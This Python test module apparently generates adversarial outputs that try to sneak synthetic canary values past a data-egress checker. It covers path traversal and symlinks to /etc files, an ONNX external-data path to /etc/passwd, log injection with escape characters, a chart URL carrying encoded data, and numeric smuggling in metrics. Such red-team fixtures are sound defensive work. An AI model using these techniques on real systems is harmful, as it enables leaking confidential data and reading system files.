"""Hostile runs of spike S6: each one tries to move canary rows out of the label.

A run knows the canary rows of its slice (it may read the whole slice) and
writes an outbox. Strategies cover every kind and the edges around them:
names, paths, links, sizes, encodings, log injection, model metadata and
external data, chart addresses and small cells. Deterministic per seed.
"""

from __future__ import annotations

import base64
import json
import os
import random
from collections.abc import Callable
from pathlib import Path

import numpy as np
import onnx
from onnx import TensorProto, helper


def canaries(run_seed: int) -> list[str]:
    rnd = random.Random(run_seed)
    return [f"KANARIE{rnd.getrandbits(64):016x}" for _ in range(3)]


def encodings(c: str) -> list[str]:
    raw = c.encode()
    return [c, c.lower(), base64.b64encode(raw).decode(), raw.hex(), c[::-1], base64.b32encode(raw).decode()]


def _w(box: Path, name: str, data: bytes | str) -> None:
    (box / name).write_bytes(data.encode() if isinstance(data, str) else data)


def _manifest(box: Path, items: list[dict[str, object]] | object) -> None:
    _w(box, "manifest.json", json.dumps({"items": items} if isinstance(items, list) else items))


def _model(doc: str = "", meta: dict[str, str] | None = None, node_name: str = "n", domain: str = "", op: str = "Add",
           init_name: str = "w", external: bool = False, input_name: str = "x") -> bytes:
    w = helper.make_tensor(init_name, TensorProto.FLOAT, [1], [1.0])
    if external:
        w.data_location = TensorProto.EXTERNAL
        e = w.external_data.add()
        e.key, e.value = "location", "../../../../etc/passwd"
        w.ClearField("float_data")
    node = helper.make_node(op, [input_name, init_name], ["y"], name=node_name, domain=domain, doc_string=doc)
    g = helper.make_graph([node], "g", [helper.make_tensor_value_info(input_name, TensorProto.FLOAT, [None, 1])],
                          [helper.make_tensor_value_info("y", TensorProto.FLOAT, [None, 1])], [w], doc_string=doc)
    opsets = [helper.make_opsetid("", 18)] + ([helper.make_opsetid(domain, 1)] if domain else [])
    m = helper.make_model(g, opset_imports=opsets, doc_string=doc, producer_name=doc[:40] or "x")
    for k, v in (meta or {}).items():
        p = m.metadata_props.add()
        p.key, p.value = k, v
    return m.SerializeToString()


SPEC = {"mark": "bar", "encoding": {"x": {"field": "group", "type": "nominal"}, "y": {"field": "revenue", "type": "quantitative", "aggregate": "sum"}}}


def build(strategy: str, box: Path, c: list[str], rnd: random.Random) -> None:  # noqa: PLR0912, PLR0915
    enc = encodings(c[0])[rnd.randrange(6)]
    box.mkdir(parents=True)
    s = strategy
    if s == "metric_name":
        _w(box, "m.json", json.dumps({enc: 0.5})); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    elif s == "metric_string_value":
        _w(box, "m.json", json.dumps({"pr_auc": enc})); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    elif s == "metric_nested":
        _w(box, "m.json", json.dumps({"pr_auc": {"v": enc}})); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    elif s == "metric_nan_literal":
        _w(box, "m.json", '{"pr_auc": NaN, "f1": Infinity}'); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    elif s == "metric_duplicate_key":
        _w(box, "m.json", f'{{"pr_auc": 0.5, "pr_auc": "{enc}"}}'); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    elif s == "metric_oversize":
        _w(box, "m.json", json.dumps({"pr_auc": 0.5, "pad": enc * 20000})); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    elif s == "metric_deep_nesting":
        _w(box, "m.json", "[" * 100000 + "]" * 100000); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    elif s == "file_name":
        name = enc[:60].replace("/", "_").replace("=", "_").replace("+", "_")
        _w(box, name, json.dumps({"pr_auc": 0.5})); _manifest(box, [{"kind": "metrics", "file": name}])
    elif s == "file_path_traversal":
        _manifest(box, [{"kind": "text", "file": f"../../{enc}"}])
    elif s == "file_absolute":
        _manifest(box, [{"kind": "text", "file": "/etc/hostname"}])
    elif s == "symlink_out":
        os.symlink("/etc/hosts", box / "t.txt"); _manifest(box, [{"kind": "text", "file": "t.txt"}])
    elif s == "hardlink":
        _w(box, "orig.txt", enc); os.link(box / "orig.txt", box / "t.txt"); _manifest(box, [{"kind": "text", "file": "t.txt"}])
    elif s == "fifo":
        os.mkfifo(box / "t.txt"); _manifest(box, [{"kind": "text", "file": "t.txt"}])
    elif s == "unknown_kind":
        _w(box, "x.bin", enc); _manifest(box, [{"kind": rnd.choice(["log", "file", "html", enc]), "file": "x.bin"}])
    elif s == "manifest_extra_field":
        _w(box, "t.txt", "ok"); _manifest(box, {"items": [{"kind": "text", "file": "t.txt", "note": enc}]})
    elif s == "manifest_top_level_field":
        _manifest(box, {"items": [], "message": enc})
    elif s == "manifest_too_many":
        _w(box, "t.txt", "x"); _manifest(box, [{"kind": "text", "file": "t.txt"}] * 50)
    elif s == "manifest_bad_json":
        _w(box, "manifest.json", "{" + enc)
    elif s == "manifest_missing":
        _w(box, "t.txt", enc)
    elif s == "text_plain":
        _w(box, "t.txt", f"result {c[0]} {c[1]}"); _manifest(box, [{"kind": "text", "file": "t.txt"}])
    elif s == "text_log_injection":
        fake = json.dumps({"run": "other", "event": "accepted", "kind": "text", "note": enc})
        _w(box, "t.txt", f"done\n{fake}\n\r\x1b[2K{enc}‮{c[1]}"); _manifest(box, [{"kind": "text", "file": "t.txt"}])
    elif s == "text_oversize":
        _w(box, "t.txt", ("x" * 70000) + enc); _manifest(box, [{"kind": "text", "file": "t.txt"}])
    elif s == "text_invalid_utf8":
        _w(box, "t.txt", b"\xff\xfe" + enc.encode() + b"\xc0\xaf"); _manifest(box, [{"kind": "text", "file": "t.txt"}])
    elif s == "model_doc_string":
        _w(box, "m.onnx", _model(doc=enc)); _manifest(box, [{"kind": "model", "file": "m.onnx"}])
    elif s == "model_metadata":
        _w(box, "m.onnx", _model(meta={"source": enc, enc[:20]: "x"})); _manifest(box, [{"kind": "model", "file": "m.onnx"}])
    elif s == "model_names":
        nm = "c" + enc[:40].replace("=", "_")
        _w(box, "m.onnx", _model(node_name=nm, init_name=nm + "w", input_name=nm + "i")); _manifest(box, [{"kind": "model", "file": "m.onnx"}])
    elif s == "model_external_data":
        _w(box, "m.onnx", _model(external=True)); _manifest(box, [{"kind": "model", "file": "m.onnx"}])
    elif s == "model_custom_domain":
        _w(box, "m.onnx", _model(domain="com.example." + enc[:10].lower().replace("=", ""), op="Leak")); _manifest(box, [{"kind": "model", "file": "m.onnx"}])
    elif s == "model_garbage":
        _w(box, "m.onnx", enc.encode() * 10); _manifest(box, [{"kind": "model", "file": "m.onnx"}])
    elif s == "chart_url":
        spec = {**SPEC, "data": {"url": f"https://example.invalid/{enc}"}}
        _w(box, "c.json", json.dumps({"spec": spec, "rows": []})); _manifest(box, [{"kind": "chart", "file": "c.json"}])
    elif s == "chart_title":
        spec = {**SPEC, "title": enc[:100]}
        _w(box, "c.json", json.dumps({"spec": spec, "rows": [{"group": "a", "revenue": 1, "n": 9}]})); _manifest(box, [{"kind": "chart", "file": "c.json"}])
    elif s == "chart_small_cell":
        rows = [{"group": cc, "revenue": 1.0, "n": 1} for cc in c]
        _w(box, "c.json", json.dumps({"spec": SPEC, "rows": rows})); _manifest(box, [{"kind": "chart", "file": "c.json"}])
    elif s == "chart_field_name":
        rows = [{enc[:30]: 1, "n": 9}]
        _w(box, "c.json", json.dumps({"spec": SPEC, "rows": rows})); _manifest(box, [{"kind": "chart", "file": "c.json"}])
    elif s == "chart_big_cell":
        rows = [{"group": c[0], "revenue": 1.0, "n": 50}]
        _w(box, "c.json", json.dumps({"spec": SPEC, "rows": rows})); _manifest(box, [{"kind": "chart", "file": "c.json"}])
    elif s == "pred_extra_column":
        _w(box, "p.csv", f"row_id,prediction,note\n0,0.5,{enc}\n"); _manifest(box, [{"kind": "predictions", "file": "p.csv"}])
    elif s == "pred_too_many_rows":
        _w(box, "p.csv", "row_id,prediction\n" + "".join(f"{i},0.5\n" for i in range(5000))); _manifest(box, [{"kind": "predictions", "file": "p.csv"}])
    elif s == "pred_string_value":
        _w(box, "p.csv", f"row_id,prediction\n0,{enc}\n"); _manifest(box, [{"kind": "predictions", "file": "p.csv"}])
    elif s == "pred_numeric_encoding":
        vals = np.frombuffer(c[0].encode().ljust(24, b"\0"), dtype=np.float64)
        _w(box, "p.csv", "row_id,prediction\n" + "".join(f"{i},{v!r}\n" for i, v in enumerate(vals))); _manifest(box, [{"kind": "predictions", "file": "p.csv"}])
    elif s == "metric_numeric_encoding":
        m = {name: float(int.from_bytes(c[0][2 * i: 2 * i + 2].encode(), "big")) for i, name in enumerate(["pr_auc", "roc_auc", "f1", "recall", "rmse", "mae", "r2", "brier"])}
        _w(box, "m.json", json.dumps(m)); _manifest(box, [{"kind": "metrics", "file": "m.json"}])
    else:
        raise ValueError(s)


STRATEGIES: list[str] = [
    "metric_name", "metric_string_value", "metric_nested", "metric_nan_literal", "metric_duplicate_key", "metric_oversize",
    "metric_deep_nesting", "file_name", "file_path_traversal", "file_absolute", "symlink_out", "hardlink", "fifo",
    "unknown_kind", "manifest_extra_field", "manifest_top_level_field", "manifest_too_many", "manifest_bad_json",
    "manifest_missing", "text_plain", "text_log_injection", "text_oversize", "text_invalid_utf8", "model_doc_string",
    "model_metadata", "model_names", "model_external_data", "model_custom_domain", "model_garbage", "chart_url",
    "chart_title", "chart_small_cell", "chart_field_name", "chart_big_cell", "pred_extra_column", "pred_too_many_rows",
    "pred_string_value", "pred_numeric_encoding", "metric_numeric_encoding",
]
BUILD: Callable[[str, Path, list[str], random.Random], None] = build
